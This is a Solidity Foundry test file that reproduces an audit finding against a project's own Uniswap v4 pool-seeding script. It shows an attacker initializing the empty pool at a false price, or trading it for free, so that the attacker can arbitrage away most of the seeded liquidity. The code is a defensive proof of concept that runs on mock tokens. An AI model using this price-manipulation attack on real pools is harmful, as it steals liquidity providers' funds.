// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IPoolManager} from "@uniswap/v4-core/src/interfaces/IPoolManager.sol";
import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {PoolIdLibrary} from "@uniswap/v4-core/src/types/PoolId.sol";
import {BalanceDelta} from "@uniswap/v4-core/src/types/BalanceDelta.sol";
import {Currency} from "@uniswap/v4-core/src/types/Currency.sol";
import {StateLibrary} from "@uniswap/v4-core/src/libraries/StateLibrary.sol";
import {PoolSwapTest} from "@uniswap/v4-core/src/test/PoolSwapTest.sol";

import {RiskParams} from "../../src/RiskParams.sol";
import {UnwindLib} from "../../src/libs/UnwindLib.sol";
import {Units} from "../../src/libs/Units.sol";
import {MockNVDAx} from "../../src/mocks/MockNVDAx.sol";
import {MockUSDC} from "../../src/mocks/MockUSDC.sol";
import {PoolSeeder} from "../../src/mocks/PoolSeeder.sol";
import {HyperCoreGateway} from "../../src/remote/HyperCoreGateway.sol";
import {Seiz3HookRemote} from "../../src/remote/Seiz3HookRemote.sol";
import {DeployHelpers} from "../../script/DeployHelpers.sol";
import {SeedPool} from "../../script/SeedPool.s.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice Audit finding 11 (.solidity-auditor/runs/20261223-030250/full-report.md): anyone can create the pool, or
///         move its price while it is empty, before SeedPool.s.sol adds liquidity. The script took whatever price it
///         found, so whoever set it bought the seed's tokens for a fraction of their value.
/// @dev The stack as DeployRemote.s.sol leaves it, with the pool not created yet: `forge script`'s default sender
///      deployed everything and runs SeedPool.s.sol. The cases run on both pools it seeds and in both token orders.
abstract contract SeedPoolPriceBase is RemoteBase {
    using PoolIdLibrary for PoolKey;
    using StateLibrary for IPoolManager;

    address internal constant LOW = 0x1111111111111111111111111111111111111111;
    address internal constant HIGH = 0x2222222222222222222222222222222222222222;

    address internal attacker = makeAddr("attacker");
    SeedPool internal script;
    PoolKey internal pool; // the one this case seeds

    function setUp() public virtual override {
        _chain();
        owner = DEFAULT_SENDER;
        usdc = MockUSDC(_nvdaxFirst() ? HIGH : LOW);
        nvdax = MockNVDAx(_nvdaxFirst() ? LOW : HIGH);
        deployCodeTo("MockUSDC.sol:MockUSDC", address(usdc));
        deployCodeTo("MockNVDAx.sol:MockNVDAx", abi.encode(owner), address(nvdax));
        _deployMorpho();
        pm = _poolManager();
        seeder = new PoolSeeder(owner, pm);
        swapRouter = new PoolSwapTest(pm);

        risk = new RiskParams(owner, creForwarder, DeployHelpers.defaultRisk());
        gateway = new HyperCoreGateway(owner, creForwarder, relayer, PERP_INDEX, DEX);
        hook = _deployHook(pm, owner);
        key = DeployHelpers.poolKey(address(usdc), address(nvdax), address(hook));
        nvdax0 = Currency.unwrap(key.currency0) == address(nvdax);
        assertEq(nvdax0, _nvdaxFirst());
        vault = _newVault();
        vm.startPrank(owner);
        hook.setVault(vault);
        // the attacker sells when it is cheapest: with the market open, at 0.3%
        Seiz3HookRemote.Settings memory s = hook.settings();
        s.feeClosed = s.feeOpen;
        hook.setSettings(s);
        vm.stopPrank();

        pool = _thin() ? DeployHelpers.thinPoolKey(address(usdc), address(nvdax)) : key;
        script = new SeedPool();
        usdc.mint(owner, 10_000_000e6); // RemoteInfra.s.sol's mint
    }

    // ─── the case ─────────────────────────────────────────────────────────

    /// @dev Market A's hookless pool, or the vault's.
    function _thin() internal pure virtual returns (bool);

    /// @dev NVDAx is currency0.
    function _nvdaxFirst() internal pure virtual returns (bool);

    /// @dev What `scripts/base-stack.sh up` seeds each pool with.
    function _seedUsdc() internal pure returns (uint256) {
        return _thin() ? 2000e6 : 200_000e6;
    }

    function _config() internal view returns (SeedPool.Config memory) {
        return SeedPool.Config({
            seeder: seeder,
            key: pool,
            usdc: address(usdc),
            nvdax: address(nvdax),
            nvdax0: nvdax0,
            thin: _thin(),
            initPrice: START_PX,
            usdcAmount: _seedUsdc(),
            rangeBps: _thin() ? 300 : 1000
        });
    }

    // ─── the attacker ─────────────────────────────────────────────────────

    /// @dev Creating a pool is open to everyone, and so is choosing its first price.
    function _createPoolAt(uint256 price) internal {
        vm.prank(attacker);
        pm.initialize(pool, UnwindLib.sqrtPriceAt(price, nvdax0));
    }

    /// @dev Trade the pool to `price` through the public router. Returns what the attacker gained, with NVDAx counted
    ///      at the oracle price.
    function _tradeTo(uint256 price) internal returns (int256 gain) {
        uint160 target = UnwindLib.sqrtPriceAt(price, nvdax0);
        uint160 current = _sqrtPrice();
        if (target == current) return 0;
        usdc.mint(attacker, 10_000_000e6);
        _mintNvdax(attacker, 100_000e18);
        vm.startPrank(attacker);
        usdc.approve(address(swapRouter), type(uint256).max);
        nvdax.approve(address(swapRouter), type(uint256).max);
        BalanceDelta d = swapRouter.swap(
            pool,
            IPoolManager.SwapParams({zeroForOne: target < current, amountSpecified: -1e30, sqrtPriceLimitX96: target}),
            PoolSwapTest.TestSettings({takeClaims: false, settleUsingBurn: false}),
            ""
        );
        vm.stopPrank();
        (int256 inNvdax, int256 inUsdc) = nvdax0 ? (d.amount0(), d.amount1()) : (d.amount1(), d.amount0());
        gain = inUsdc + inNvdax * int256(START_PX) / 1e18;
    }

    /// @dev What the attacker gains from the seeded pool: trade it to the oracle, less the pool's fee, beyond which a
    ///      trade loses money.
    function _arbitrage() internal returns (int256) {
        uint256 fee = _thin() ? 5 : 30; // bps
        uint256 price = _price();
        if (price > START_PX * (10_000 + fee) / 10_000) return _tradeTo(START_PX * (10_000 + fee) / 10_000);
        if (price < START_PX * (10_000 - fee) / 10_000) return _tradeTo(START_PX * (10_000 - fee) / 10_000);
        return 0;
    }

    // ─── helpers ──────────────────────────────────────────────────────────

    function _sqrtPrice() internal view returns (uint160 sqrtPriceX96) {
        (sqrtPriceX96,,,) = pm.getSlot0(pool.toId());
    }

    /// @dev USDC (6 dec) per NVDAx in the pool.
    function _price() internal view returns (uint256) {
        return UnwindLib.usdcPerNvdaxAt(_sqrtPrice(), nvdax0);
    }

    // ─── the attack ───────────────────────────────────────────────────────

    /// @dev One call, no money: create the pool first at ten times the price. Then sell NVDAx into the seed.
    function test_strangerCreatesThePoolAtTenTimesThePrice() public {
        _createPoolAt(10 * START_PX);
        script.seed(_config());
        assertApproxEqRel(_price(), 10 * START_PX, 1e12, "the seed trusts the stranger's price");
        assertGt(_arbitrage(), int256(_seedUsdc() * 80 / 100), "and the stranger takes most of it");
    }

    /// @dev The same the other way: a tenth of the price, and the stranger buys the minted NVDAx.
    function test_strangerCreatesThePoolAtATenthOfThePrice() public {
        _createPoolAt(START_PX / 10);
        script.seed(_config());
        assertApproxEqRel(_price(), START_PX / 10, 1e12, "the seed trusts the stranger's price");
        assertGt(_arbitrage(), int256(_seedUsdc() * 5), "ten times the NVDAx, sold for a tenth");
    }

    /// @dev Creating the pool at the right price doesn't help on its own: a swap through an empty pool costs nothing.
    function test_strangerMovesAnEmptyPoolForFree() public {
        vm.prank(owner);
        seeder.initialize(pool, UnwindLib.sqrtPriceAt(START_PX, nvdax0));
        assertEq(_tradeTo(10 * START_PX), 0, "no liquidity: the move is free");
        script.seed(_config());
        assertGt(_arbitrage(), int256(_seedUsdc() * 80 / 100));
    }

    /// @dev The report's check lets a price through that is off by up to `rangeBps`: 10% on the vault's pool, 3% on
    ///      market A's. That is already worth taking.
    function test_aPriceInsideTheSeedsRangeIsWorthTaking() public {
        uint256 rangeBps = _config().rangeBps;
        _createPoolAt(START_PX * (10_000 + rangeBps) / 10_000);
        script.seed(_config());
        int256 gain = _arbitrage();
        assertGt(gain, int256(_seedUsdc() / 100), "over 1% of the seed");
    }
}

contract SeedVaultPoolTest is SeedPoolPriceBase {
    function _thin() internal pure override returns (bool) {
        return false;
    }

    function _nvdaxFirst() internal pure virtual override returns (bool) {
        return false;
    }
}

contract SeedVaultPoolNvdaxFirstTest is SeedVaultPoolTest {
    function _nvdaxFirst() internal pure override returns (bool) {
        return true;
    }
}

contract SeedThinPoolTest is SeedPoolPriceBase {
    function _thin() internal pure override returns (bool) {
        return true;
    }

    function _nvdaxFirst() internal pure virtual override returns (bool) {
        return false;
    }
}

contract SeedThinPoolNvdaxFirstTest is SeedThinPoolTest {
    function _nvdaxFirst() internal pure override returns (bool) {
        return true;
    }
}
